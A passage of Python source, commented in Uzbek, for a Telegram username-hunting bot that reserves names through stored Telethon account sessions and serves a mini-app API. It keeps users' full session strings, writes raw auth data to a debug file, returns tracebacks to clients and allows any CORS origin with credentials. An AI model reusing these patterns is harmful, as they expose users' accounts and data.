                        f"🎯 <b>Bo'sh noyob username topildi!</b>\n\n"
                        f"Username: <b>@{uname}</b>\n"
                        f"Uzunlik: {len(uname)} harf\n\n"
                        f"Bu username hozir <b>bo'sh</b>. Sizga band qilaymi?"
                    )
                    for _adm in ADMIN_IDS:
                        try:
                            await bot.send_message(_adm, notify_text, parse_mode="HTML", reply_markup=kb)
                        except Exception as _ne:
                            logger.debug(f"🏆 Admin {_adm} ga bildirish xatosi: {_ne}")
                    logger.info(f"🏆 @{uname} bo'sh — adminlarga Ha/Yo'q so'rovi yuborildi.")
                    # Keyingi tekshiruvgacha biroz kutamiz
                    await asyncio.sleep(random.uniform(8, 12))

                except Exception as target_err:
                    logger.debug(f"🏆 Target tekshiruv xatosi @{uname}: {target_err}")

                # Har bir tekshiruv orasida 8-12 soniya kutamiz
                await asyncio.sleep(random.uniform(8, 12))

        except Exception as loop_err:
            import traceback
            logger.error(f"🏆 Admin Premium Hunter loop xato: {loop_err}\n{traceback.format_exc()}")

        await asyncio.sleep(5.0)


async def _premium_api_check(uname: str, sessions: list, dead_set: set):
    """Username bo'shligini Telethon orqali tekshiradi. Bir nechta sessiyani
    navbat bilan sinaydi; yaroqsiz (AuthKeyUnregistered) sessiyani dead_set ga qo'shadi.
    Qaytaradi: (status, info) — status: free|taken|purchase|invalid|flood|error|dead."""
    from telethon.tl.functions.account import CheckUsernameRequest
    from telethon.errors import (
        UsernamePurchaseAvailableError, UsernameInvalidError,
        FloodWaitError, AuthKeyUnregisteredError
    )
    for sess in sessions:
        if not sess or sess in dead_set:
            continue
        try:
            _lock = _get_session_lock(sess)
            async with _lock:
                client = await _get_fast_client(sess)
                res = await asyncio.wait_for(client(CheckUsernameRequest(uname)), timeout=5.0)
            return ('free' if res is True else 'taken', sess)
        except UsernamePurchaseAvailableError:
            return ('purchase', sess)
        except UsernameInvalidError:
            return ('invalid', sess)
        except FloodWaitError as fe:
            return ('flood', getattr(fe, 'seconds', 10))
        except AuthKeyUnregisteredError:
            dead_set.add(sess)
            logger.warning(f"🏆 Sessiya yaroqsiz (AuthKeyUnregistered) — ro'yxatdan chiqarildi")
            continue
        except Exception as e:
            return ('error', f"{type(e).__name__}: {e}")
    return ('dead', None)


async def _reserve_premium_username(session_string: str, uname: str):
    """Berilgan sessiya ostida kanal ochib, username'ni band qiladi.
    Qaytaradi: (success: bool, channel_id | None, error: str | None)."""
    from telethon.tl.functions.channels import CreateChannelRequest, UpdateUsernameRequest, DeleteChannelRequest
    from telethon.tl.types import InputChannel

    client = None
    ch_id = ch_hash = None
    success = False
    try:
        _lock = _get_session_lock(session_string)
        async with _lock:
            client = await _get_fast_client(session_string)
            ch = await client(CreateChannelRequest(
                title=uname.capitalize(),
                about=f"Premium username @{uname} — @usernamechi_bot",
                megagroup=False
            ))
            ch_id = ch.chats[0].id
            ch_hash = ch.chats[0].access_hash
            await client(UpdateUsernameRequest(
                channel=InputChannel(ch_id, ch_hash),
                username=uname
            ))
            success = True
        return True, ch_id, None
    except Exception as e:
        # Yarim ochilgan kanalni tozalaymiz
        if ch_id and ch_hash and not success and client:
            try:
                await client(DeleteChannelRequest(channel=InputChannel(ch_id, ch_hash)))
            except Exception:
                pass
        return False, None, str(e)


@router.callback_query(F.data.startswith("pfind_yes_"))
async def premium_find_yes(call: CallbackQuery):
    """Admin 'Ha' bosdi — bo'sh premium username'ni band qilamiz."""
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Faqat adminlar uchun", show_alert=True)
        return
    try:
        target_id = int(call.data.rsplit("_", 1)[1])
    except Exception:
        await call.answer("Xato")
        return

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT username, status FROM admin_premium_targets WHERE id=?", (target_id,)) as c:
            row = await c.fetchone()
    if not row:
        await call.answer("Topilmadi", show_alert=True)
        return
    uname = row['username']
    if row['status'] == 'claimed':
        await call.answer("Allaqachon band qilingan", show_alert=True)
        try:
            await call.message.edit_reply_markup(reply_markup=None)
        except Exception:
            pass
        return

    # Band qiluvchi sessiyalar: tugmani bosgan admin → asosiy admin → stealth zaxira.
    # (Biri yaroqsiz bo'lsa topilgan nom yo'qolmasligi uchun ketma-ket sinaladi.)
    candidate_sessions = []
    presser = await get_user(call.from_user.id)
    if presser and presser.get('session_string'):
        candidate_sessions.append(presser['session_string'])
    main_admin = await get_user(ADMIN_IDS[0])
    if main_admin and main_admin.get('session_string'):
        candidate_sessions.append(main_admin['session_string'])
    candidate_sessions.extend(STEALTH_SESSIONS)
    # Takrorlarni olib tashlaymiz (tartibni saqlab)
    candidate_sessions = list(dict.fromkeys(s for s in candidate_sessions if s))
    if not candidate_sessions:
        await call.answer("Admin Telegram sessiyasi ulanmagan!", show_alert=True)
        return

    await call.answer("Band qilinmoqda...")
    ok, ch_id, err = False, None, "sessiya yo'q"
    for _sess in candidate_sessions:
        ok, ch_id, err = await _reserve_premium_username(_sess, uname)
        if ok:
            break
        if 'AuthKeyUnregistered' in (err or ''):
            continue  # yaroqsiz sessiya — keyingisini sinaymiz
        break  # boshqa xato (masalan band bo'lib qolgan) — qayta sinamaymiz
    if ok:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute(
                "UPDATE admin_premium_targets SET status='claimed', claimed_at=? WHERE id=?",
                (time.time(), target_id)
            )
            await db.commit()
        try:
            await call.message.edit_text(
                f"✅ <b>Band qilindi:</b> @{uname}\n"
                f"Kanal ID: <code>{ch_id}</code>",
                parse_mode="HTML"
            )
        except Exception:
            pass
        logger.info(f"🏆 Admin {call.from_user.id} @{uname} ni band qildi (kanal {ch_id})")
    else:
        # Band qilib bo'lmadi — ehtimol oraliqda kimdir olib qo'ydi
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute("UPDATE admin_premium_targets SET status='hunting', last_checked=0 WHERE id=?", (target_id,))
            await db.commit()
        try:
            await call.message.edit_text(
                f"❌ <b>Band qilib bo'lmadi:</b> @{uname}\n"
                f"Sabab: <code>{(err or '')[:150]}</code>",
                parse_mode="HTML"
            )
        except Exception:
            pass
        logger.warning(f"🏆 @{uname} band qilib bo'lmadi: {err}")


@router.callback_query(F.data.startswith("pfind_no_"))
async def premium_find_no(call: CallbackQuery):
    """Admin 'Yo'q' bosdi — bu username o'tkazib yuboriladi."""
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Faqat adminlar uchun", show_alert=True)
        return
    try:
        target_id = int(call.data.rsplit("_", 1)[1])
    except Exception:
        await call.answer("Xato")
        return
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute(
            "UPDATE admin_premium_targets SET status='skipped' WHERE id=? AND status!='claimed'",
            (target_id,)
        )
        await db.commit()
    await call.answer("O'tkazib yuborildi")
    try:
        await call.message.edit_text(
            (call.message.html_text or call.message.text or "") + "\n\n❌ <i>Rad etildi</i>",
            parse_mode="HTML"
        )
    except Exception:
        try:
            await call.message.edit_reply_markup(reply_markup=None)
        except Exception:
            pass

# ─── FASTAPI APP ──────────────────────────────

class SubscriptionMiddleware(BaseHTTPMiddleware):
    async def dispatch(self, request: Request, call_next):
        path = request.url.path
        try:
            if (path.startswith("/api/") 
                and not path.startswith("/api/admin/") 
                and path not in ("/api/check_subscription", "/api/auth/webhook")
            ):
                init_data = request.headers.get("X-Telegram-Init-Data", "")
                if not init_data:
                    init_data = request.query_params.get("init_data", "")
                
                if init_data:
                    user = verify_init_data(init_data)
                    if user and isinstance(user, dict) and "id" in user:
                        user_id = user["id"]
                        unsubbed = await get_unsubscribed_channels(bot, user_id)
                        if unsubbed:
                            return JSONResponse(
                                status_code=403,
                                content={
                                    "error": "subscription_required", 
                                    "channels": [dict(c) for c in unsubbed]
                                }
                            )
            response = await call_next(request)
            if path.startswith("/api/admin/") or path == "/admin":
                response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
                response.headers["Pragma"] = "no-cache"
                response.headers["Expires"] = "0"
            return response
        except Exception as e:
            import traceback
            logger.error(f"Middleware Error: {e}\n{traceback.format_exc()}")
            return JSONResponse(status_code=500, content={"error": "MIDDLEWARE_ERROR", "detail": str(e)})


from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

# CORS middleware to prevent Telegram Webview/Mini App request blocks
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

app.add_middleware(SubscriptionMiddleware)

# Static files
if os.path.exists("static"):
    app.mount("/static", StaticFiles(directory="static"), name="static")

_start_time = time.time()

@app.get("/health")
async def health_check():
    """Railway va monitoring tizimlar uchun health check endpoint."""
    db_ok = False
    db_users = 0
    db_monitoring = 0
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            async with db.execute("SELECT COUNT(*) FROM users") as cur:
                row = await cur.fetchone()
                db_users = row[0] if row else 0
            async with db.execute("SELECT COUNT(*) FROM monitoring_tasks WHERE status='monitoring'") as cur:
                row = await cur.fetchone()
                db_monitoring = row[0] if row else 0
        db_ok = True
    except Exception as e:
        logger.warning(f"/health DB xato: {e}")

    uptime_sec = int(time.time() - _start_time)
    hours, rem = divmod(uptime_sec, 3600)
    mins, secs = divmod(rem, 60)

    return JSONResponse({
        "status": "ok" if db_ok else "degraded",
        "uptime": f"{hours}h {mins}m {secs}s",
        "db": "connected" if db_ok else "error",
        "users_total": db_users,
        "active_monitoring": db_monitoring,
        "stealth_clients": len(stealth_clients),
    })

@app.get("/ping")
async def ping():
    """Oddiy yashash tekshiruvi (Telegram webhook uchun ham)."""
    return {"ok": True}

# ── Helper: Telegram initData verifikatsiya ────
def verify_init_data(init_data: str) -> dict | None:
    """Telegram WebApp initData HMAC-SHA256 verifikatsiyasi."""
    try:
        from urllib.parse import parse_qsl
        if not init_data: return None
        params = dict(parse_qsl(init_data, keep_blank_values=True))
        received_hash = params.pop('hash', '')
        data_check = '\n'.join(f'{k}={v}' for k, v in sorted(params.items()))
        secret = hmac.new(b'WebAppData', BOT_TOKEN.encode(), hashlib.sha256).digest()
        calc_hash = hmac.new(secret, data_check.encode(), hashlib.sha256).hexdigest()
        if not hmac.compare_digest(calc_hash, received_hash):
            return None
        user_str = params.get('user', '{}')
        return json.loads(user_str)
    except Exception:
        return None

async def check_if_fragment_username(http_session, uname: str) -> bool:
    """
    Tekshiradi: Username Fragment.com da sotuvdami (NFT/auction)?

    Qaytaradi:
    - True  → Fragment da aktiv auktsion (Available) yoki sotilgan (Sold/Unavailable)
              Nishonga qo'yib bo'lmaydi
    - False → Oddiy Telegram username (Taken) yoki Telegram da bo'sh
              Nishonga qo'yish mumkin

    Mantiq:
    - 302 Redirect  → Fragment'da sahifasi yo'q → oddiy Telegram bo'sh username → False
    - tm-status-taken   → Telegram da band, Fragment ga tegishli emas → False
    - tm-status-avail   → Fragment auksionida sotilmoqda              → True
    - tm-status-unavail → Sotilgan/yaroqsiz Fragment NFT              → True
    - Boshqa holat      → Xavfsiz yoq, False qaytaramiz
    """
    try:
        url = f"https://fragment.com/username/{uname}"
        async with http_session.get(url, timeout=5.0, allow_redirects=False) as resp:
            # 302 → Fragment sahifasi yo'q → Bu Telegram'da bo'sh yoki boshqa URI
            if resp.status in (301, 302, 303, 307, 308):
                return False
            if resp.status != 200:
                return False
            text = await resp.text()
            # CSS class bilan aniq holat aniqlash
            if 'tm-status-avail' in text:
                return True   # Fragment da sotuvda (aktiv auktsion)
            if 'tm-status-unavail' in text:
                return True   # Fragment da sotilgan yoki yaroqsiz NFT
            if 'tm-status-taken' in text:
                return False  # Telegram da band, Fragment ga aloqasi yo'q
            return False
    except Exception as e:
        logger.debug(f"check_if_fragment_username error @{uname}: {e}")
        return False



def get_admin_token(telegram_id: int) -> str:
    secret = BOT_TOKEN + str(telegram_id)
    return hashlib.sha256(secret.encode()).hexdigest()[:32]

# ── Mini App Pages ─────────────────────────────
@app.get("/app")
async def mini_app():
    with open("static/app/index.html", encoding="utf-8") as f:
        content = f.read()
    # Server build versionini HTML ichiga inject qilamiz — Telegram WebView keshini majburiy yangilash uchun
    inject = (
        f'<script id="__bv__">window.__BUILD_VER__="{APP_BUILD_VERSION}";'
        f'(function(){{'
        f'var bv=window.__BUILD_VER__||"0";'
        f'var stored=localStorage.getItem("__app_bv__");'
        f'if(stored&&stored!==bv){{'
        f'localStorage.clear();sessionStorage.clear();'
        f'localStorage.setItem("__app_bv__",bv);'
        f'window.location.reload(true);'
        f'}}else if(!stored){{localStorage.setItem("__app_bv__",bv);}}'
        f'}})();'
        f'</script>\n</head>'
    )
    content = content.replace("</head>", inject, 1)
    return HTMLResponse(content=content, headers={
        "Cache-Control": "no-store, no-cache, must-revalidate, max-age=0",
        "Pragma": "no-cache",
        "Expires": "0"
    })

@app.get("/admin")
async def admin_panel():
    with open("static/admin/index.html", encoding="utf-8") as f:
        return HTMLResponse(content=f.read(), headers={
            "Cache-Control": "no-store, no-cache, must-revalidate, max-age=0"
        })

# ── Debug endpointlar o'chirildi (xavfsizlik) ──────────────────────────────
# /debug_db, /logs, /test_token — production da yopiq


# ── Mini App API ───────────────────────────────

@app.get("/api/check_subscription")
async def api_check_subscription(request: Request):
    init_data = request.headers.get("X-Telegram-Init-Data", "")
    if not init_data: raise HTTPException(403)
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    
    user_id = user['id']
    unsubbed = await get_unsubscribed_channels(bot, user_id, bypass_cache=True)
    if not unsubbed:
        # Referral logic: Obunadan muvaffaqiyatli o'tsa, reward beramiz
        await process_referral_reward(user_id)
        return {"ok": True}
    else:
        return {"ok": False, "channels": [dict(c) for c in unsubbed]}

@app.get("/api/bonus/status")
async def api_bonus_status(request: Request):
    init_data = request.headers.get("X-Telegram-Init-Data", "")
    if not init_data: raise HTTPException(403)
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    
    tid = user['id']
    u = await get_user(tid)
    if not u:
        return {"ok": False, "error": "Foydalanuvchi topilmadi"}

    has_telegram = bool(u.get('session_string'))
    
    # Obunani tekshirish
    unsubbed = await get_unsubscribed_channels(bot, tid, bypass_cache=False)
    is_subscribed = not bool(unsubbed)

    # Bugungi sana (Toshkent vaqti UTC+5)
    uz_time = time.time() + 5 * 3600
    today_str = time.strftime('%Y-%m-%d', time.gmtime(uz_time))
    
    already_claimed = (u.get('last_bonus_date') == today_str)
    bonus_amount = int(await get_setting("daily_bonus_amount", 1000))

    return {
        "ok": True,
        "has_telegram": has_telegram,
        "is_subscribed": is_subscribed,
        "already_claimed": already_claimed,
        "bonus_amount": bonus_amount
    }

@app.post("/api/bonus/claim")
async def api_bonus_claim(request: Request):
    init_data = request.headers.get("X-Telegram-Init-Data", "")
    if not init_data: raise HTTPException(403)
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    
    tid = user['id']
    u = await get_user(tid)
    if not u:
        return {"ok": False, "error": "Foydalanuvchi topilmadi"}

    # 1. Telegram ulanganligini tekshirish
    if not u.get('session_string'):
        return {"ok": False, "error": "Kunlik bonusni olish uchun avval Akkaunt bo'limida shaxsiy Telegram akkauntingizni botga ulashingiz kerak!"}

    # 2. Obunani tekshirish
    unsubbed = await get_unsubscribed_channels(bot, tid, bypass_cache=True)
    if unsubbed:
        return {"ok": False, "error": "Kunlik bonusni olish uchun avval barcha majburiy obuna kanallariga a'zo bo'lishingiz shart!"}

    # 3. Bugungi sanani tekshirish
    uz_time = time.time() + 5 * 3600
    today_str = time.strftime('%Y-%m-%d', time.gmtime(uz_time))

    if u.get('last_bonus_date') == today_str:
        return {"ok": False, "error": "Siz bugungi kunlik bonusni allaqachon qabul qilib oldingiz! Keyingi bonusni ertaga olishingiz mumkin."}

    # 4. Bonus berish
    bonus_amount = int(await get_setting("daily_bonus_amount", 1000))
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute(
            "UPDATE users SET balance = balance + ?, last_bonus_date = ? WHERE telegram_id = ?",
            (bonus_amount, today_str, tid)
        )
        await db.commit()

    return {"ok": True, "message": f"🎉 Tabriklaymiz! Kunlik bonus muvaffaqiyatli qabul qilindi: +{bonus_amount:,} so'm balansingizga qo'shildi!"}

async def process_referral_reward(user_id: int):
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            # Check users table
            async with db.execute("SELECT referrer_id, reward_given FROM users WHERE telegram_id=?", (user_id,)) as c:
                u_row = await c.fetchone()
            
            if u_row and u_row['referrer_id'] and not u_row['reward_given']:
                ref_id = u_row['referrer_id']
                # Check referrals table
                async with db.execute("SELECT id FROM referrals WHERE user_id=?", (user_id,)) as c:
                    ref_exists = await c.fetchone()
                
                if not ref_exists:
                    # Give reward
                    await db.execute("UPDATE users SET balance = balance + 1000 WHERE telegram_id=?", (ref_id,))
                    await db.execute("UPDATE users SET reward_given = 1 WHERE telegram_id=?", (user_id,))
                    await db.execute("INSERT INTO referrals (referrer_id, user_id, reward_given, reward_amount) VALUES (?, ?, 1, 1000)", (ref_id, user_id))
                    await db.commit()
                    
                    try:
                        await bot.send_message(ref_id, f"🎁 <b>Referral Bonus!</b>\nSizning do'stingiz majburiy obunadan o'tdi.\nBalansingizga <b>+1000 so'm</b> qo'shildi!", parse_mode="HTML")
                    except: pass
    except Exception as e:
        logger.error(f"process_referral_reward error: {e}")

async def _update_profile_clock_now(session_string, enable=True, tid=None):
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.account import UpdateProfileRequest
    import datetime
    import re
    try:
        client = TelegramClient(StringSession(session_string), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()
        if me:
            first_name = me.first_name or ""
            base_name = re.sub(r'\s*\|\s*(?:[\U0001F550-\U0001F567\U0000231A\U0000231B\u23F0\u23F1\u23F2\u23F3\u23F8-\u23FA\u2600-\u27BF][\uFE0F]?\s*)?\d{2}:\d{2}', '', first_name).strip()
            base_name = base_name[:50]
            
            if enable:
                # Base ismni bazaga saqlaymiz (keyingi yangilanishlarda get_me() shart emas)
                if tid:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE users SET clock_base_name=? WHERE telegram_id=?", (base_name, tid))
                        await db.commit()
                uzb_tz = datetime.timezone(datetime.timedelta(hours=5))
                current_time = datetime.datetime.now(uzb_tz).strftime("%H:%M")
                new_first_name = f"{base_name} | {current_time}"
            else:
                # O'chirganda base ismni bazadan olib tashlaymiz
                if tid:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE users SET clock_base_name='' WHERE telegram_id=?", (tid,))
                        await db.commit()
                new_first_name = base_name
                
            if new_first_name != first_name:
                last_name = me.last_name or ""
                await client(UpdateProfileRequest(first_name=new_first_name, last_name=last_name))
                await asyncio.sleep(0.3)  # Paket jo'natilishini kutish
    except Exception as e:
        logger.error(f"Instant clock update error: {e}")
    finally:
        if 'client' in locals() and client.is_connected():
            await client.disconnect()

@app.post("/api/toggle_clock")
async def api_toggle_clock(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data', ''))
    if not user:
        raise HTTPException(403)
    tid = user['id']
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT clock_enabled, session_string FROM users WHERE telegram_id=?", (tid,)) as c:
            row = await c.fetchone()
        if not row:
            return {"ok": False, "error": "User not found"}
        if not row['session_string']:
            return {"ok": False, "error": "Avval Akkaunt bo'limida profilingizni ulang!"}
        
        new_val = 1 if row['clock_enabled'] == 0 else 0
        await db.execute("UPDATE users SET clock_enabled=? WHERE telegram_id=?", (new_val, tid))
        await db.commit()
    
    # DB ni yangiladik — UI ga darhol javob beramiz (tez!)
    # Telegram profilini orqa fonda yangilaymiz (sekin API kutilmaydi)
    asyncio.create_task(_update_profile_clock_now(row['session_string'], new_val == 1, tid))
        
    return {"ok": True, "clock_enabled": new_val}

@app.get("/api/user")
async def api_user(init_data: str = ""):
    try:
        user = verify_init_data(init_data)
        
        # DEBUG LOGGING (vaqtinchalik)
        import datetime
        try:
            with open("/app/data/debug_api.txt", "a", encoding="utf-8") as f:
                f.write(f"\n--- {datetime.datetime.now()} ---\n")
                f.write(f"INIT_DATA: {init_data}\n")
                f.write(f"USER_VERIFIED: {user}\n")
        except: pass
        
        if not user:
            raise HTTPException(403, "Invalid init_data")
        tid = user['id']
        await create_or_update_user(user)
        row = await get_user(tid)
        
        try:
            with open("/app/data/debug_api.txt", "a", encoding="utf-8") as f:
                f.write(f"USER_ROW_FROM_DB: {dict(row) if row else None}\n")
        except: pass
        
        # Count stats
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            async with db.execute("SELECT COUNT(*) FROM orders WHERE telegram_id=?", (tid,)) as c:
                total_orders = (await c.fetchone())[0]
            async with db.execute("SELECT COUNT(*) FROM registered_usernames ru JOIN orders o ON ru.order_id=o.id WHERE o.telegram_id=?", (tid,)) as c:
                total_usernames = (await c.fetchone())[0]
            async with db.execute("SELECT COUNT(*) FROM users WHERE referred_by=?", (tid,)) as c:
                referral_count = (await c.fetchone())[0]
                
        bot_username = await get_cached_bot_username()
        ref_link = f"https://t.me/{bot_username}?start=ref_{tid}"
        
        premium_price = int(await get_setting("premium_price", 20000))
        monitor_price = int(await get_setting("monitor_price", 10000))
        listing_price = int(await get_setting("listing_price", 1000))
        
        return {"balance": row["balance"] if row else 0, 
                "seller_balance": row.get("seller_balance", 0) if row else 0,
                "free_searches": row.get("free_searches", 1) if row else 1,
                "session_string": bool(row["session_string"]) if row else False,
                "first_name": row.get("first_name", "") if row else "",
                "is_premium": row.get("is_premium", 0) if row else 0,
                "premium_until": row.get("premium_until", "") if row else "",
                "total_orders": total_orders, "total_usernames": total_usernames,
                "referral_count": referral_count,
                "ref_link": ref_link,
                "premium_price": premium_price,
                "premium_price": premium_price,
                "monitor_price": monitor_price,
                "listing_price": listing_price,
                "clock_enabled": row.get("clock_enabled", 0) if row else 0}
    except Exception as e:
        import traceback
        return {"error": f"API_USER_ERROR: {str(e)}\n{traceback.format_exc()}"}


@app.post("/api/account/set_username")
async def api_account_set_username(request: Request):
    """Foydalanuvchi tanlagan username ni uning Telegram profiliga TEZKOR o'rnatadi."""
    data = await request.json()
    user = verify_init_data(data.get('init_data', ''))
    if not user: raise HTTPException(403)
    tid = user['id']
    username = data.get('username', '').strip().lstrip('@')
    source_channel_id = data.get('channel_id')  # Frontend dari yuborilsa ishlatamiz
    if not username:
        return {"ok": False, "error": "Username kiritilmadi"}

    row = await get_user(tid)
    if not row or not row.get('session_string'):
        return {"ok": False, "error": "Akkaunt ulanmagan"}

    from telethon.tl.functions.account import UpdateUsernameRequest as AccountUpdateUsernameRequest
    from telethon.tl.functions.channels import GetAdminedPublicChannelsRequest, UpdateUsernameRequest as ChannelUpdateUsernameRequest

    client = None
    try:
        client = await asyncio.wait_for(_get_fast_client(row['session_string']), timeout=8)
        
        # Agar kanal ID frontend dan kelmasa — kanal ro'yxatidan topamiz
        if not source_channel_id:
            req = GetAdminedPublicChannelsRequest(by_location=False, check_limit=False)
            res_ch = await client(req)
            for ch in res_ch.chats:
                if getattr(ch, 'username', '').lower() == username.lower():
                    source_channel_id = ch.id
                    break

        if source_channel_id:
            # Kanaldan username olib, profilga o'rnatishni PARALLEL bajaramiz
            old_me = await client.get_me()
            old_username = old_me.username or ""
            
            # 1-qadam: Kanaldan username'ni olib, profilga qo'yamiz (parallel)
            await asyncio.gather(
                client(ChannelUpdateUsernameRequest(channel=source_channel_id, username="")),
                return_exceptions=True
            )
            # 2-qadam: Profilga o'rnatish (shu zahotiyoq)
            await client(AccountUpdateUsernameRequest(username=username))
            
            # 3-qadam: Eski profil username'ini kanalga qaytarish — FONDA (kutmaydi)
            if old_username:
                _sess = row['session_string']
                _ch_id = source_channel_id
                _old_u = old_username
                async def restore_old():
                    try:
                        _cl = await _get_fast_client(_sess)
                        await _cl(ChannelUpdateUsernameRequest(channel=_ch_id, username=_old_u))
                        await _cl.disconnect()
                        _telethon_cache.pop(_sess, None)
                    except Exception:
                        pass
                asyncio.create_task(restore_old())
        else:
            # Oddiy profil username (kanal emas) — to'g'ridan to'g'ri o'rnatamiz
            await client(AccountUpdateUsernameRequest(username=username))
        
        return {"ok": True, "message": f"@{username} profilingizga o'rnatildi!"}
    except asyncio.TimeoutError:
        return {"ok": False, "error": "Ulanish vaqti tugadi. Qayta urinib ko'ring."}
    except Exception as e:
        logger.error(f"Set username error: {e}")
        return {"ok": False, "error": str(e)}
    finally:
        # Har doim disconnect — resource leak oldini olish
        if client:
            try:
                await client.disconnect()
            except Exception:
                pass
            _telethon_cache.pop(row['session_string'], None)


@app.post("/api/referral/send_promo")
async def api_referral_send_promo(request: Request):
    """Foydalanuvchiga rasmli reklama xabar yuboradi — u xohlagan guruhga forward qiladi."""
    data = await request.json()
    user = verify_init_data(data.get('init_data', ''))
    if not user:
        raise HTTPException(403)
    tid = user['id']

    try:
        bot_username = await get_cached_bot_username()
        ref_link = f"https://t.me/{bot_username}?start=ref_{tid}"

        promo_caption = (
            "🎯 <b>Orzuingizdagi username — 1 soniyada!</b>\n\n"
            "🔍 Username qidirish — bo'sh nomlar topib beradi\n"
            "🎯 Poylash — bo'shagan zahoti avtomatik band qiladi\n"
            "🛒 Bozor — username sotish & sotib olish\n"
            "🔄 Almashtirish — 1 bosishda profilingizga o'rnatish\n\n"
            "🎁 Har bir do'st uchun <b>+1 000 so'm bonus!</b>\n\n"
            "👇 Hoziroq bosing:"
        )

        kb = InlineKeyboardMarkup(inline_keyboard=[[
            InlineKeyboardButton(text="🚀 Botga kirish (+1,000 so'm bonus)", url=ref_link)
        ]])

        import os
        banner_path = os.path.join(os.path.dirname(__file__), "static", "promo_banner.jpg")
        if os.path.exists(banner_path):
            from aiogram.types import FSInputFile
            photo = FSInputFile(banner_path)
            await bot.send_photo(
                chat_id=tid,
                photo=photo,
                caption=promo_caption,
                parse_mode="HTML",
                reply_markup=kb
            )
        else:
            await bot.send_message(
                chat_id=tid,
                text=promo_caption,
                parse_mode="HTML",
                reply_markup=kb
            )

        return {"ok": True}
    except Exception as e:
        logger.error(f"send_promo error: {e}")
        return {"ok": False, "error": str(e)}


@app.get("/api/account/usernames")

async def api_account_usernames(init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    tid = user['id']
    row = await get_user(tid)
    
    usernames = []
    seen = set()

    # 1. TELETHON — Hozir haqiqatan egalik qilinayotgan usernamelar (session bo'lsa)
    telethon_owned = set()  # Telethon orqali tasdiqlangan usernamelar

    if row and row.get('session_string'):
        client = None
        try:
            from telethon.tl.functions.channels import GetAdminedPublicChannelsRequest
            client = await asyncio.wait_for(_get_fast_client(row['session_string']), timeout=6)

            me, ch_res = await asyncio.wait_for(
                asyncio.gather(
                    client.get_me(),
                    client(GetAdminedPublicChannelsRequest(by_location=False, check_limit=False)),
                    return_exceptions=True
                ),
                timeout=8
            )

            # Shaxsiy profil username
            if not isinstance(me, Exception) and me and me.username:
                uname = me.username.lower()
                telethon_owned.add(uname)
                if uname not in seen:
                    seen.add(uname)
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        async with db.execute("SELECT id FROM listings WHERE LOWER(username)=LOWER(?) AND status='active'", (me.username,)) as c:
                            is_listed = bool(await c.fetchone())
                    usernames.insert(0, {"username": me.username, "title": "Shaxsiy profil", "channel_id": None, "is_listed": is_listed})

            # Kanal va guruh usernamelar
            if not isinstance(ch_res, Exception) and ch_res:
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    for ch in ch_res.chats:
                        uname = getattr(ch, 'username', None)
                        title = getattr(ch, 'title', None)
                        if uname:
                            telethon_owned.add(uname.lower())
                            if uname.lower() not in seen:
                                if getattr(ch, 'creator', False) or getattr(ch, 'admin_rights', None):
                                    seen.add(uname.lower())
                                    async with db.execute("SELECT id FROM listings WHERE LOWER(username)=LOWER(?) AND status='active'", (uname,)) as lc:
                                        is_listed = bool(await lc.fetchone())
                                    usernames.append({"username": uname, "title": title or "Kanal/Guruh", "channel_id": ch.id, "is_listed": is_listed})
        except asyncio.TimeoutError:
            logger.warning(f"Telethon usernames timeout for user {tid} — DB fallback")
        except Exception as e:
            logger.warning(f"Telethon usernames fetch warning ({tid}): {e}")
        finally:
            # Har doim disconnect qilish — resource leak oldini olish!
            if client:
                try:
                    await client.disconnect()
                except Exception:
                    pass
                _telethon_cache.pop(row['session_string'], None)

    # 2. BAZADAN — Buyurtma orqali band qilingan usernamelar
    #    Agar Telethon session mavjud bo'lsa, faqat hozir ham egalik qilinayotganlarini ko'rsatamiz.
    #    Session yo'q bo'lsa — hamma DB usernamelarini ko'rsatamiz (tekshira olmaymiz).
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("""
            SELECT DISTINCT ru.username
            FROM registered_usernames ru
            JOIN orders o ON ru.order_id = o.id
            WHERE o.telegram_id=? AND ru.username IS NOT NULL AND ru.username != ''
            ORDER BY ru.id DESC LIMIT 50
        """, (tid,)) as c:
            for r in await c.fetchall():
                u = r['username']
                if not u:
                    continue
                # Telethon session bo'lsa — faqat hozir egalik qilinayotganlarni qo'sh
                if row and row.get('session_string'):
                    if u.lower() not in telethon_owned:
                        continue  # Bu username endi foydalanuvchida yo'q — o'tkazib yubor
                if u.lower() not in seen:
                    seen.add(u.lower())
                    async with db.execute("SELECT id FROM listings WHERE LOWER(username)=LOWER(?) AND status='active'", (u,)) as lc:
                        is_listed = bool(await lc.fetchone())
                    usernames.append({
                        "username": u,
                        "title": "Buyurtma orqali band qilingan",
                        "channel_id": None,
                        "is_listed": is_listed
